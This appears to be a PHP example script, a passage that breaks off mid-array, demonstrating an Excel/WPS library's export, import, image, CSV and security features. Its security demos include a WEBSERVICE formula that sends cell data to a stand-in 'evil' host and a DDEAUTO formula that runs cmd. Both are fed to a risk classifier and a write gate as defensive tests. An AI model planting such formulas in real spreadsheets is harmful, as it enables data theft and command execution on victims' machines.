<?php

/**
 * ============================================================================
 * Excel / WPS 工具类完整使用示例
 * ============================================================================
 *
 * 本文件所有示例均可直接运行（需先 composer install）：
 *   php src/Office/Excel/examples.php
 *
 * 示例会把生成的 xlsx 与图片写入项目内固定目录：
 *   src/Office/Excel/test_output/
 * 文件默认保留便于用 WPS / Excel 打开验证；已开启 FileCleaner 自动清理兜底
 * （7 天 / 200 个 / 200MB，仅清理超时或超额的最旧文件）。
 * 结尾会统一打印每个文件的绝对路径与字节数，方便逐一核对。
 */

declare(strict_types=1);

use zxf\Utils\Office\Excel\Cell;
use zxf\Utils\Office\Excel\Csv;
use zxf\Utils\Office\Excel\DataTable;
use zxf\Utils\Office\Excel\Excel;
use zxf\Utils\Office\Excel\Export;
use zxf\Utils\Office\Excel\Finance;
use zxf\Utils\Office\Excel\Formula;
use zxf\Utils\Office\Excel\Import;
use zxf\Utils\Office\Excel\Macro;
use zxf\Utils\Office\Excel\Response;
use zxf\Utils\Office\Excel\Structured;
use zxf\Utils\Office\Excel\Security;
use zxf\Utils\Office\Excel\Style;

require dirname(__DIR__, 3).'/vendor/autoload.php';

/** 示例输出目录：固定在项目内，便于查看验证（由 FileCleaner 按配额自动清理） */
$workDir = dirname(__DIR__, 3).'/src/Office/Excel/test_output';
zxf\Utils\Office\FileCleaner::register($workDir, [
    'max_age' => 604800,
    'max_files' => 200,
    'max_bytes' => 209715200,
]);
$imageDir = $workDir.'/images';
if (! is_dir($imageDir) && ! mkdir($imageDir, 0755, true) && ! is_dir($imageDir)) {
    throw new RuntimeException("无法创建示例输出目录：{$imageDir}");
}

/** 本次生成的文件绝对路径清单，结尾统一列出 */
$generatedFiles = [];

/** 简单分隔线输出 */
function section(string $title): void
{
    echo "\n".str_repeat('=', 60)."\n{$title}\n".str_repeat('=', 60)."\n";
}

/**
 * 确认文件真实落盘并登记到清单，避免"报告成功但文件不存在"。
 *
 * @param  array<int,string>  $generatedFiles
 */
function reportFile(string $path, array &$generatedFiles): void
{
    $real = realpath($path);
    if ($real === false || ! is_file($real)) {
        throw new RuntimeException("文件未成功生成：{$path}");
    }
    $generatedFiles[] = $real;
    echo "已生成文件：{$real}（".filesize($real)." 字节）\n";
}

try {
    /* --------------------------------------------------------------------
     * 示例 1：导出多工作表（合并单元格、列宽、表头加粗、冻结窗格、自动筛选）
     * ------------------------------------------------------------------ */
    section('示例 1：导出多工作表');

    $reportPath = $workDir.'/资产清单.xlsx';
    Export::make()
        ->setFileName('资产清单.xlsx')
        ->setCreator('资产管理系统')
        ->addSheet('资产清单', [
            ['序号', '资产名称', '购入日期', '金额', '备注'],
            [1, '联想笔记本', new DateTimeImmutable('2026-01-02 10:30:00'), 5999.99, '办公用'],
            [2, '显示器', new DateTimeImmutable('2025-06-15'), 1299.00, null],
            [3, '投影仪', new DateTimeImmutable('2024-03-08'), 3499.50, '会议室'],
        ], [
            'merge'      => ['A1:E1'],     // 合并首行
            'widths'     => ['A' => 8, 'B' => 20, 'C' => 20, 'D' => 12, 'E' => 16],
            'header'     => true,          // 首行加粗
            'freeze'     => 'A2',          // 冻结首行
            'autofilter' => 'A2:E5',       // 自动筛选
        ])
        ->addSheet('月度汇总', [
            ['月份', '金额'],
            ['2026-01', 5999.99],
            ['2025-06', 1299.00],
        ], ['widths' => ['A' => 14, 'B' => 14]])
        ->save($reportPath);
    reportFile($reportPath, $generatedFiles);

    /* --------------------------------------------------------------------
     * 示例 2：一次性读取全部工作表
     * ------------------------------------------------------------------ */
    section('示例 2：一次性读取全部工作表');

    $data = Import::read($reportPath, [
        'date_format'        => 'Y-m-d',
        'include_image_data' => false, // 文件无图片，关闭二进制返回
    ]);

    echo '工作表：'.implode(' / ', array_keys($data))."\n";
    foreach ($data as $sheetName => $sheet) {
        echo "【{$sheetName}】{$sheet['max_row']} 行 × {$sheet['max_col']} 列，"
            .'合并区域 '.count($sheet['merges'])." 处\n";
        foreach (array_slice($sheet['rows'], 0, 3) as $row) {
            echo '  '.json_encode($row, JSON_UNESCAPED_UNICODE)."\n";
        }
    }

    /* --------------------------------------------------------------------
     * 示例 3：分步读取单个工作表
     * ------------------------------------------------------------------ */
    section('示例 3：分步读取单个工作表');

    $reader = Import::make($reportPath);
    echo '工作表数量：'.$reader->sheetCount()."\n";
    $firstSheet = $reader->getSheetData(0);
    echo '首个工作表名称：'.$firstSheet['name']."\n";
    echo 'B2 单元格值：'.json_encode($firstSheet['rows'][1][1], JSON_UNESCAPED_UNICODE)."\n";
    $reader->close();

    /* --------------------------------------------------------------------
     * 示例 4：自定义安全阈值
     * ------------------------------------------------------------------ */
    section('示例 4：自定义安全阈值');

    $security = new Security([
        'max_source_size'       => 20 * 1024 * 1024,  // 源文件上限 20MB
        'max_uncompressed_size' => 100 * 1024 * 1024, // 解压总量上限 100MB
        'max_images'            => 100,               // 最多 100 张图片
        'reject_macros'         => true,              // 拒绝宏
    ]);
    $safeReader = Import::make($reportPath, $security);
    echo '安全阈值自定义后读取工作表数：'.$safeReader->sheetCount()."\n";
    $safeReader->close();

    /* --------------------------------------------------------------------
     * 示例 5：公式与防公式注入
     * ------------------------------------------------------------------ */
    section('示例 5：公式与防公式注入');

    $formulaPath = $workDir.'/公式示例.xlsx';
    Export::make()
        ->addSheet('公式表', [
            ['说明', '值', '求和'],
            ['普通文本=开头', '=1+1', 10], // 显式开启 formulas 后，'=1+1' 会写成公式
            ['数值', 20, 30],
        ], ['formulas' => true])
        ->save($formulaPath);
    reportFile($formulaPath, $generatedFiles);

    $formulaData = Import::read($formulaPath, ['include_image_data' => false]);
    $formulaSheet = $formulaData['公式表'];
    echo '公式映射：'.json_encode($formulaSheet['formulas'], JSON_UNESCAPED_UNICODE)."\n";
    echo 'B2 缓存值：'.json_encode($formulaSheet['rows'][1][1], JSON_UNESCAPED_UNICODE)."\n";

    /* --------------------------------------------------------------------
     * 示例 6：保存到本地 / 二进制输出
     * ------------------------------------------------------------------ */
    section('示例 6：保存到本地 / 二进制输出');

    $binary = Export::make()
        ->addSheet('Sheet1', [['项目', '值'], ['测试', 123]])
        ->output(); // 返回 xlsx 二进制字符串，需自行写入文件或上传

    $binaryPath = $workDir.'/二进制导出.xlsx';
    file_put_contents($binaryPath, $binary);
    reportFile($binaryPath, $generatedFiles);
    echo '二进制长度：'.strlen($binary)." 字节\n";
    echo '二进制可读取：'.(Import::read($binaryPath, ['include_image_data' => false]) ? '是' : '否')."\n";

    /* --------------------------------------------------------------------
     * 示例 7：图片读取与落盘（用自造含 WPS DISPIMG 图片的样本演示）
     * ------------------------------------------------------------------ */
    section('示例 7：图片读取与落盘（自定义命名）');

    $imagePath = $workDir.'/带图片.xlsx';
    $zip = new ZipArchive;
    if ($zip->open($imagePath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        throw new RuntimeException("无法创建示例 xlsx：{$imagePath}");
    }
    $nsMain = 'http://schemas.openxmlformats.org/spreadsheetml/2006/main';
    $nsPkg = 'http://schemas.openxmlformats.org/package/2006/relationships';
    $nsRel = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    // 1x1 透明 PNG
    $png = base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==');
    $zip->addFromString('[Content_Types].xml', '<?xml version="1.0"?>'
        .'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        .'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        .'<Default Extension="xml" ContentType="application/xml"/>'
        .'<Default Extension="png" ContentType="image/png"/>'
        .'<Override PartName="/xl/cellimages.xml" ContentType="application/vnd.wps-officedocument.cellimage+xml"/>'
        .'</Types>');
    $zip->addFromString('_rels/.rels', '<?xml version="1.0"?>'
        .'<Relationships xmlns="'.$nsPkg.'"><Relationship Id="rId1" Type="'.$nsRel.'/officeDocument" Target="xl/workbook.xml"/></Relationships>');
    $zip->addFromString('xl/workbook.xml', '<?xml version="1.0"?>'
        .'<workbook xmlns="'.$nsMain.'" xmlns:r="'.$nsRel.'"><sheets><sheet name="图片表" sheetId="1" r:id="rId1"/></sheets></workbook>');
    $zip->addFromString('xl/_rels/workbook.xml.rels', '<?xml version="1.0"?>'
        .'<Relationships xmlns="'.$nsPkg.'">'
        .'<Relationship Id="rId1" Type="'.$nsRel.'/worksheet" Target="worksheets/sheet1.xml"/>'
        .'<Relationship Id="rId2" Type="http://www.wps.cn/officeDocument/2020/cellImage" Target="cellimages.xml"/>'
        .'</Relationships>');
    $zip->addFromString('xl/worksheets/sheet1.xml', '<?xml version="1.0"?>'
        .'<worksheet xmlns="'.$nsMain.'"><sheetData><row r="2"><c r="G2" t="str"><f>_xlfn.DISPIMG("ID_DEMO",1)</f><v>_xlfn.DISPIMG("ID_DEMO",1)</v></c></row></sheetData></worksheet>');
    $zip->addFromString('xl/cellimages.xml', '<?xml version="1.0"?>'
        .'<etc:cellImages xmlns:etc="http://www.wps.cn/officeDocument/2013/etCustomData" '
        .'xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing" '
        .'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" '
        .'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
        .'<etc:cellImage><xdr:pic><xdr:nvPicPr><xdr:cNvPr id="2" name="ID_DEMO"/>'
        .'<xdr:cNvPicPr/></xdr:nvPicPr><xdr:blipFill><a:blip r:embed="rId1"/>'
        .'<a:stretch><a:fillRect/></a:stretch></xdr:blipFill><xdr:spPr/></xdr:pic></etc:cellImage>'
        .'</etc:cellImages>');
    $zip->addFromString('xl/_rels/cellimages.xml.rels', '<?xml version="1.0"?>'
        .'<Relationships xmlns="'.$nsPkg.'"><Relationship Id="rId1" Type="'.$nsRel.'/image" Target="media/image1.png"/></Relationships>');
    $zip->addFromString('xl/media/image1.png', $png);
    $zip->close();
    reportFile($imagePath, $generatedFiles);

    $imageData = Import::read($imagePath, [
        'image_path'          => $imageDir,
        'replace_image_value' => true,
        'include_image_data'  => false,
        'image_namer'         => static fn (string $sheet, int $row, int $col, string $cl, string $ext): string
            => "custom_{$sheet}_{$row}_{$col}.{$ext}",
    ]);

    $images = $imageData['图片表']['images'];
    echo '识别图片数量：'.count($images)."\n";
    foreach ($images as $image) {
        echo "  来源={$image['source']} 单元格={$image['cell']} 文件={$image['filename']} "
            ."大小={$image['size']} 字节\n";
        if (isset($image['path'])) {
            reportFile($image['path'], $generatedFiles);
        }
    }
    echo 'G2 单元格已被替换为图片路径：'
        .json_encode($imageData['图片表']['rows'][1][6], JSON_UNESCAPED_UNICODE)."\n";

    /* --------------------------------------------------------------------
     * 示例 8：导出多表 + 单元格图片，并用 Import 读回验证
     * ------------------------------------------------------------------ */
    section('示例 8：导出多表带图片并回读验证');

    $pngFile = $imageDir.'/示例图片.png';
    file_put_contents($pngFile, $png);
    reportFile($pngFile, $generatedFiles);

    $exportImagePath = $workDir.'/多表带图片导出.xlsx';
    Export::make()
        ->setFileName('多表带图片导出.xlsx')
        ->addSheet('资产清单', [
            ['编号', '资产名称', '照片'],
            [1, '红色标牌', null],
            [2, '蓝色标牌', null],
        ], [
            'merge'  => ['A1:C1'],
            'widths' => ['A' => 8, 'B' => 20, 'C' => 16],
            'header' => true,
            'images' => [
                ['cell' => 'C2', 'data' => $png, 'width' => 48, 'height' => 32],
                ['cell' => 'C3', 'data' => $png],
            ],
        ])
        ->addSheet('图片明细', [['说明', '预览'], ['同图复用', null]])
        ->addImage('B3', $pngFile, 40, 30) // 路径方式
        ->save($exportImagePath);
    reportFile($exportImagePath, $generatedFiles);

    $exportedImages = Import::read($exportImagePath, ['include_image_data' => false]);
    foreach ($exportedImages as $sheetName => $sheet) {
        echo "  [{$sheetName}] 图片 ".count($sheet['images'])." 张\n";
        foreach ($sheet['images'] as $image) {
            echo "    来源={$image['source']} 单元格={$image['cell']} 大小={$image['size']} 字节\n";
        }
    }

    section('示例 9：WPS 单元格内嵌图片模式（DISPIMG + cellimages.xml）');
    $wpsExportPath = $workDir.'/WPS单元格内嵌图片.xlsx';
    Export::make()
        ->setImageMode(Export::IMAGE_MODE_WPS)
        ->setFileName('WPS单元格内嵌图片.xlsx')
        ->addSheet('图片矩阵', [
            ['编号', '名称', '预览'],
            [1, '单元格内嵌图片 A', null],
            [2, '单元格内嵌图片 B', null],
        ], [
            'merge'  => ['A1:C1'],
            'widths' => ['A' => 8, 'B' => 24, 'C' => 16],
            'header' => true,
            'images' => [
                ['cell' => 'C2', 'data' => $png, 'width' => 48, 'height' => 32],
                ['cell' => 'C3', 'data' => $png, 'width' => 40, 'height' => 30],
            ],
        ])
        ->addSheet('说明', [['模式', '说明'], ['wps', '=_xlfn.DISPIMG + xl/cellimages.xml，WPS 原生单元格内嵌']])
        ->save($wpsExportPath);
    reportFile($wpsExportPath, $generatedFiles);

    $wpsReadBack = Import::read($wpsExportPath, ['include_image_data' => false]);
    foreach ($wpsReadBack as $sheetName => $sheet) {
        echo "  [{$sheetName}] 图片 ".count($sheet['images'])." 张\n";
        foreach ($sheet['images'] as $image) {
            echo "    来源={$image['source']} 单元格={$image['cell']} 大小={$image['size']} 字节\n";
        }
    }

    section('示例 10：一行式简洁接口 + 表格高级用法 + Excel 单元格内嵌图片');
    $quickPath = $workDir.'/简洁接口高级特性.xlsx';
    Export::saveAs($quickPath, [
        '资产清单' => [
            'rows' => [
                ['编号', '名称', '照片', '日期', '金额', '状态'],
                [1, '红色标牌', null, new DateTimeImmutable('2026-01-02 10:30:00'), 5999.99, '完成'],
                [2, '蓝色标牌', null, new DateTimeImmutable('2025-06-15'), 1299.00, '待审'],
            ],
            'merge'              => ['A1:F1'],
            'widths'             => ['A' => 8, 'B' => 20, 'C:D' => 16, 'E' => 22, 'F' => 12],
            'rowHeights'         => [1 => 30, '2:3' => 60],
            'header'             => true,
            'styles'             => [
                'A1:F1' => ['bold' => true, 'color' => 'FFFFFF', 'fill' => '4472C4',
                            'align' => 'center', 'valign' => 'center', 'wrap' => true],
                'A2:F3' => ['border' => 'thin', 'valign' => 'center'],
            ],
            'numberFormats'      => ['E2:E3' => '#,##0.00'],
            'conditionalFormats' => [[
                'range' => 'E2:E3', 'type' => 'cellIs', 'operator' => 'greaterThan',
                'formula' => '5000', 'fill' => 'FFC7CE', 'color' => '9C0006',
            ]],
            'dataValidations'    => [['range' => 'F2:F3', 'type' => 'list', 'formula1' => '"完成,待审,取消"']],
            'hyperlinks'         => ['B2' => 'https://example.com/item/1'],
            'comments'           => ['B2' => '单元格批注示例'],
            'hiddenCols'         => ['G'],
            'tabColor'           => '2E75B6',
            'protect'            => true,
            'printTitleRows'     => '1:1',
            'pageOrientation'    => 'landscape',
            'images'             => ['C2' => ['data' => $png, 'alt' => '红色标牌']],
        ],
        '汇总' => [['项目', '数值'], ['工作表数', 2]],
    ], ['image_mode' => Export::IMAGE_MODE_EXCEL]);
    reportFile($quickPath, $generatedFiles);

    $quickData = Import::read($quickPath, ['include_styles' => true, 'include_image_data' => false]);
    $quickMain = $quickData['资产清单'];
    echo '  sheetNames='.json_encode(Import::sheetNames($quickPath), JSON_UNESCAPED_UNICODE)."\n";
    echo '  图片来源='.($quickMain['images'][0]['source'] ?? '无')
        .'；图片单元格='.($quickMain['images'][0]['cell'] ?? '无')."\n";
    echo '  表头加粗='.var_export($quickMain['cell_styles']['A1']['bold'] ?? false, true)
        .'；金额格式='.($quickMain['cell_styles']['E2']['format'] ?? '无')."\n";
    echo '  条件格式='.count($quickMain['conditional_formats'])
        .'；数据验证='.count($quickMain['validations'])
        .'；批注='.count($quickMain['comments'])."\n";

    /* --------------------------------------------------------------------
     * 示例 11：统一门面 + 表格对象 + 打印/页眉页脚/大纲 + 全局属性
     * ------------------------------------------------------------------ */
    section('示例 11：统一门面 + 表格对象 + 打印设置 + 全局属性');

    $advancedPath = $workDir.'/全功能高级报表.xlsx';
    Excel::write($advancedPath, [
        '销售明细' => [
            'rows' => [
                ['订单号', '客户', '金额', '数量', '日期'],
                ['SO-1001', '甲公司', 1250.50, 3, new DateTimeImmutable('2026-01-05')],
                ['SO-1002', '乙公司', 980.00, 2, new DateTimeImmutable('2026-01-06')],
            ],
            'merge'              => ['A1:E1'],
            'widths'             => ['A' => 14, 'B' => 18, 'C' => 14, 'D' => 10, 'E' => 20],
            'freeze'             => 'A2',
            'autofilter'         => 'A1:E3',
            'styles'             => ['A1:E1' => Style::header(), 'C2:C3' => Style::currency()],
            'tables'             => [[
                'name'        => 'SalesTable',
                'ref'         => 'A1:E3',
                'style'       => 'TableStyleMedium2',
                'banded_rows' => true,
                'columns'     => ['订单号', '客户', '金额', '数量', '日期'],
            ]],
            'headerFooter'       => ['oddHeader' => '&C销售报表', 'oddFooter' => '&R第 &P / &N 页'],
            'printOptions'       => ['horizontalCentered' => true, 'gridLines' => true],
            'pageMargins'        => ['left' => 0.5, 'right' => 0.5],
            'paperSize'          => 9,
            'breakRows'          => [2],
            'outline'            => ['rows' => [['range' => '2:3', 'level' => 1]]],
            'conditionalFormats' => [
                ['range' => 'C2:C3', 'type' => 'dataBar', 'color' => '638EC6'],
                ['range' => 'D2:D3', 'type' => 'colorScale'],
                ['range' => 'A2:A3', 'type' => 'duplicateValues', 'fill' => 'FFC7CE'],
            ],
            'dataValidations'    => [[
                'range' => 'D2:D10', 'type' => 'whole', 'operator' => 'between',
                'formula1' => '1', 'formula2' => '100', 'errorTitle' => '输入无效',
                'error' => '数量须为 1~100 的整数',
            ]],
        ],
    ], [
        'properties'    => ['title' => '全功能测试', 'creator' => 'zxf', 'company' => '示例公司', 'keywords' => ['Excel', 'WPS']],
        'defined_names' => ['金额列' => '销售明细!$C$2:$C$3'],
        'calc_mode'     => 'auto',
        'max_cells'     => 10000,
        'max_bytes'     => 10485760,
    ]);
    reportFile($advancedPath, $generatedFiles);

    $advancedMeta = Excel::meta($advancedPath);
    $advancedSheet = $advancedMeta['sheets'][0];
    echo '  工作表数='.$advancedMeta['sheet_count']
        .'；合并='.count($advancedSheet['merges'])
        .'；筛选='.($advancedSheet['autofilter'] ?? '无')
        .'；冻结='.($advancedSheet['freeze_panes'] ?? '无')
        .'；表格对象='.count($advancedSheet['tables'])."\n";
    echo '  纸张='.($advancedSheet['paper_size'] ?? '无')
        .'；页眉='.($advancedSheet['header_footer']['oddHeader'] ?? '无')
        .'；文档标题='.($advancedMeta['properties']['title'] ?? '无')."\n";

    /* --------------------------------------------------------------------
     * 示例 12：显式公式映射、单元格类型与公式注入防护
     * ------------------------------------------------------------------ */
    section('示例 12：显式公式映射、单元格类型与公式注入防护');

    $typedPath = $workDir.'/公式与类型控制.xlsx';
    Excel::write($typedPath, [
        '类型控制' => [
            'rows' => [
                ['说明', '值'],
                ['用户输入（防注入）', '=1+1'],
                ['显式公式', null],
                ['强制文本', '+86-13800000000'],
                ['布尔值', 'true'],
                ['日期文本', '2026-01-02 10:30:00'],
            ],
            'formulas'  => ['B3' => ['formula' => 'SUM(1,2)', 'value' => 3]],
            'cellTypes' => [
                'B4' => 'text',
                'B5' => 'boolean',
                'B6' => 'date',
            ],
        ],
    ]);
    reportFile($typedPath, $generatedFiles);

    $typedData = Excel::read($typedPath, ['include_formulas' => true]);
    echo '  B2 用户输入（应保持文本）='.json_encode($typedData['类型控制']['rows'][1][1], JSON_UNESCAPED_UNICODE)."\n";
    echo '  B3 显式公式='.json_encode($typedData['类型控制']['formulas']['B3'] ?? '无', JSON_UNESCAPED_UNICODE)."\n";
    echo '  B5 布尔值='.json_encode($typedData['类型控制']['rows'][4][1], JSON_UNESCAPED_UNICODE)."\n";
    echo '  B6 日期='.json_encode($typedData['类型控制']['rows'][5][1], JSON_UNESCAPED_UNICODE)."\n";

    /* --------------------------------------------------------------------
     * 示例 13：流式迭代、行列范围筛选与只读元数据
     * ------------------------------------------------------------------ */
    section('示例 13：流式迭代、行列范围筛选与只读元数据');

    $streamCount = 0;
    foreach (Excel::iterate($advancedPath, [
        'row_range'    => '1:3',
        'column_range' => 'A:C',
        'with_meta'    => true,
    ]) as $streamRow) {
        $streamCount++;
        echo '  行 '.$streamRow['row'].'：'.json_encode($streamRow['cells'], JSON_UNESCAPED_UNICODE)."\n";
    }
    echo '  流式迭代行数='.$streamCount."\n";

    $filtered = Excel::read($advancedPath, ['row_range' => '2:3', 'column_range' => 'A:C']);
    echo '  过滤后尺寸='.$filtered['销售明细']['max_row'].'行 × '.$filtered['销售明细']['max_col']."列\n";

    /* --------------------------------------------------------------------
     * 示例 14：CSV 读写与格式互转
     * ------------------------------------------------------------------ */
    section('示例 14：CSV 读写与格式互转');

    $csvPath = $workDir.'/销售明细.csv';
    Excel::toCsv($advancedPath, $csvPath, '销售明细');
    reportFile($csvPath, $generatedFiles);

    $csvRows = Csv::rows($csvPath);
    echo '  CSV 行数='.count($csvRows).'；首行='.json_encode($csvRows[0], JSON_UNESCAPED_UNICODE)."\n";

    $csvBackPath = $workDir.'/CSV转回Excel.xlsx';
    Excel::fromCsv($csvPath, $csvBackPath);
    reportFile($csvBackPath, $generatedFiles);
    echo '  回读 Excel 行数='.count(Excel::rows($csvBackPath))."\n";

    $csvBinary = Csv::binary([['文本', '=1+1']], ['escape_formula' => true]);
    echo '  CSV 公式注入防护='.(str_contains($csvBinary, "'=1+1") ? '已启用' : '未启用')."\n";

    /* --------------------------------------------------------------------
     * 示例 15：框架自适应下载响应（CLI 自动落盘）
     * ------------------------------------------------------------------ */
    section('示例 15：框架自适应下载响应');

    $responseBinary = Excel::binary(['Sheet1' => [['项目', '值'], ['测试', 42]]]);
    $response = Excel::response($responseBinary, '下载示例.xlsx');
    echo '  响应类='.get_class($response).'；Content-Length='.($response instanceof Response ? $response->headers()['Content-Length'] : '框架响应')."\n";
    Response::saveCli($responseBinary, 'CLI下载示例.xlsx', $workDir);
    reportFile($workDir.'/CLI下载示例.xlsx', $generatedFiles);

    /* --------------------------------------------------------------------
     * 示例 16：Cell 坐标工具与语义异常体系
     * ------------------------------------------------------------------ */
    section('示例 16：Cell 坐标工具与语义异常体系');

    echo '  A1 -> 索引 '.Cell::columnToIndex('A').'；XFD -> 索引 '.Cell::columnToIndex('XFD')."\n";
    echo '  索引 27 -> 列 '.Cell::indexToColumn(27)."\n";
    echo '  区域规范化 C3:A1 -> '.Cell::normalizeRange('C3:A1')."\n";
    echo '  表头样式预设='.json_encode(Style::header(), JSON_UNESCAPED_UNICODE)."\n";

    try {
        Import::make($workDir.'/不存在的文件.xlsx');
    } catch (\Throwable $exception) {
        echo '  捕获异常：'.get_class($exception).' - '.$exception->getMessage()."\n";
    }

    /* --------------------------------------------------------------------
     * 示例 17：结构级文件类型判定与危险公式闸
     * ------------------------------------------------------------------ */
    section('示例 17：文件类型判定（Detector）与危险公式闸');

    // isExcel：不信任扩展名，按 ZIP 中央目录结构判定
    $liePath = $workDir.'/冒充文档.docx';        // 内容是 xlsx、扩展名撒谎
    file_put_contents($liePath, Excel::binary(['S' => [['a', 1]]]));
    echo '  冒充 .docx 的 xlsx：Excel::isExcel='.var_export(Excel::isExcel($liePath), true)
        .'，detectFormat='.Excel::detectFormat($liePath)."\n";
    echo '  真表格文件：isExcel='.var_export(Excel::isExcel($typedPath), true)
        .'，inspect kind='.(Excel::inspect($typedPath)['kind'] ?? '?')."\n";
    $csvInspect = Excel::inspect($workDir.'/销售明细.csv');
    echo '  CSV 判定：isExcel='.var_export(Excel::isExcel($workDir.'/销售明细.csv'), true)
        .'，kind='.$csvInspect['kind']."\n";

    // 危险公式分级：formulaRisk 静态分类
    foreach (['=WEBSERVICE("http://evil/?"&A1)', "=DDEAUTO(\"cmd\",\"/c calc\")", '=1+SUM(1,2)'] as $probeFormula) {
        $risk = Security::formulaRisk($probeFormula);
        echo '  公式 '.str_replace("\n", '', $probeFormula).' → '
            .($risk === null ? '安全' : $risk['level'].'（'.$risk['reason'].'）')."\n";
    }

    // 写侧闸门：高危公式直接拒绝写出
    try {
        Excel::write($workDir.'/不应存在.xlsx', [
            'S' => ['rows' => [['x', 'y']], 'formulas' => ['B1' => '=DDEAUTO("cmd","/c calc")']],
        ]);
        echo "  ⚠ 高危公式未被写出闸门拦截！\n";
    } catch (\zxf\Utils\Office\Excel\Exception\WriteException $exception) {
        echo '  写侧高危公式被拒：'.$exception->getMessage()."\n";
    }

    // 写侧 medium：放行但计入 flaggedFormulas 供审计
    $flagBuilder = Export::make()->addSheet('外带审计', [['说明', '公式']], [
        'formulas' => ['B1' => '=WEBSERVICE("https://api.example.com/quote")'],
    ]);
    $flagPath = $workDir.'/外带公式标记.xlsx';
    $flagBuilder->save($flagPath);
    reportFile($flagPath, $generatedFiles);
    echo '  medium 外带公式放行并标记：flagged_formulas='
        .json_encode($flagBuilder->flaggedFormulas(), JSON_UNESCAPED_UNICODE)."\n";

    /* --------------------------------------------------------------------
     * 示例 18：quick 一行式 / auto 列宽 / pivot 聚合 / FileGuard 落盘安全
     * ------------------------------------------------------------------ */
    section('示例 18：quick / auto 列宽 / pivot / 落盘文件守卫');

    $orderRows = [
        ['订单号', '客户', '地区', '金额', '下单日期'],
        ['SO-1001', '甲公司', '华东', 1250.5, '2026-01-05'],
        ['SO-1002', '乙公司', '华北', 980.00, '2026-01-06'],
        ['SO-1003', '甲公司', '华东', 730.00, '2026-01-07'],
    ];
    $quickPath = Excel::quick($workDir.'/18_零配置快速导出.xlsx', $orderRows, '订单明细');
    reportFile($quickPath, $generatedFiles);
    echo '  quick 落盘权限='.substr(sprintf('%o', fileperms($quickPath)), -4)
        .'（FileGuard 强制 0444，可访问不可执行）'."\n";

    $pivotDefinition = Excel::pivot($orderRows, ['客户'], [
        '总金额' => ['column' => '金额', 'func' => 'sum'],
        '单数'   => ['column' => '订单号', 'func' => 'count'],
        '最大单' => ['column' => '金额', 'func' => 'max'],
    ]);
    $pivotPath = $workDir.'/18_客户汇总透视.xlsx';
    Excel::write($pivotPath, $pivotDefinition);
    reportFile($pivotPath, $generatedFiles);
    foreach (Excel::read($pivotPath)['数据透视']['rows'] as $pivotLine) {
        echo '  透视行：'.implode(' | ', array_map('strval', $pivotLine))."\n";
    }

    // 系统关键目录写保护
    try {
        Excel::write('/etc/cron.d/evil.xlsx', ['S' => [['x']]]);
        echo "  ⚠ 系统目录写入未被拦截！\n";
    } catch (\zxf\Utils\Office\Excel\Exception\WriteException $exception) {
        echo '  写 /etc 被 FileGuard 拒绝：'.$exception->getMessage()."\n";
    }

    // 上传目录加固（.htaccess 幂等 + nginx 片段）
    $uploadDir = $workDir.'/exports_demo';
    $guard = zxf\Utils\Office\FileGuard::protectUploadDir($uploadDir);
    echo '  protectUploadDir：.htaccess='.var_export($guard['htaccess'], true)
        .'，index='.var_export($guard['index'], true)
        .'，isProtected='.var_export(zxf\Utils\Office\FileGuard::isProtected($uploadDir), true)."\n";
    echo '  nginx 片段首行：'.explode("\n", $guard['nginx'])[0]."\n";

    // ===== 示例 19：嵌入附件 / WPS 私有关系修复 / 代码文件过滤 =====
    $attFile = $workDir.'/示例附件_数据.txt';
    file_put_contents($attFile, "Excel 安全附件示例\n中文 / English / 12345\n");
    $attPath = $workDir.'/19_带附件与WPS图片.xlsx';
    $attExport = zxf\Utils\Office\Excel\Export::make()
        ->setImageMode(zxf\Utils\Office\Excel\Export::IMAGE_MODE_WPS)
        ->addSheet('附件与图片', [['编号', '图片', '说明'], [1, null, 'WPS 单元格内嵌图片 + 安全附件']], [
            'widths' => ['A' => 10, 'B' => 22, 'C' => 38],
            'rowHeights' => [2 => 80],
        ])
        ->addImage('B2', $pngFile, 110, 80)
        ->addAttachment('C2', $attFile);
    $attExport->save($attPath);
    reportFile($attPath, $generatedFiles);

    $zipCheck = new ZipArchive;
    $zipCheck->open($attPath);
    $wbRels = (string) $zipCheck->getFromName('xl/_rels/workbook.xml.rels');
    $zipCheck->close();
    echo '  WPS 私有关系 workbook.xml.rels 含 cellImage='.var_export(str_contains($wbRels, 'http://www.wps.cn/officeDocument/2020/cellImage'), true)."\n";
    $attData = Excel::read($attPath, ['attachments' => true, 'attachment_binary' => true, 'include_image_data' => true]);
    echo '  WPS 图片数='.count($attData['附件与图片']['images'])
        .'；附件数='.count($attData['附件与图片']['attachments'])
        .'；附件二进制一致='.(($attData['附件与图片']['attachments'][0]['binary'] ?? '') === file_get_contents($attFile) ? '是' : '否')."\n";
    echo '  Detector::isCodeFile(.php)='.var_export(zxf\Utils\Office\Detector::isCodeFile($workDir.'/filter_probe.php'), true)."\n";

    section('结构化二维数组解析与自定义列名');
    $structuredPath = $workDir.'/结构化体测报告.xlsx';
    $excelExport = Export::make()->addSheet('表1', [
        ['...的体测报告单'],
        ['序号', '姓名', '头像', '性别', '年龄', '身高', '体重', '肺活量', '综合测评结果'],
        ['1001', '张三', null, '男', '12', '156', '52', '70/ml', '合格'],
    ], ['formulas' => ['I3' => 'IF(E3>=12,"合格","不合格")']]);
    $excelExport->addImageData('C3', base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', true));
    $excelExport->save($structuredPath);
    reportFile($structuredPath, $generatedFiles);
    $coordinateData = Structured::fromFile($structuredPath, ['image_path' => $workDir.'/extracted_images']);
    echo '  坐标键：sheet1.title='.$coordinateData['sheet1']['title']
        .'，row_2.B2='.$coordinateData['sheet1']['rows']['row_2']['B2']."\n";
    $namedData = Excel::structured($structuredPath, [
        'image_path' => $workDir.'/extracted_images',
        'columns' => [[1 => 'index', 2 => 'name', 3 => 'avatar', 4 => 'gender', 5 => 'age',
